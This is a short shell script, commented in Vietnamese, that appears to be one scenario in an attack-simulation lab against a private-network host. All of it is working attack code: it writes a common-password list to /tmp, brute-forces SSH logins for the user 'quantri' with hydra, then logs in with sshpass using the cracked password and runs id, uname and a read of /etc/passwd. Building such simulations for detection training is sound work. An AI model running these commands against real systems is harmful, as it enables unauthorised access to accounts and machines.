#!/bin/sh
# KỊCH BẢN 2 — Dò mật khẩu SSH (brute force) rồi đăng nhập thành công (chạy trên mophong-attacker)
printf "123456\npassword\nadmin\nqwerty\nletmein\n111111\nabc123\nmonkey\niloveyou\nsunshine\nprincess\nfootball\nshadow\nmaster\nwelcome\nlogin\npassw0rd\ntrustno1\nbaseball\ndragon\n" > /tmp/pass.txt
hydra -l quantri -P /tmp/pass.txt -t 4 -f -I ssh://10.66.0.30
echo "[*] Đăng nhập bằng mật khẩu vừa dò được"
sshpass -p dragon ssh -o StrictHostKeyChecking=no quantri@10.66.0.30 'id; uname -a; cat /etc/passwd | head -3' || true
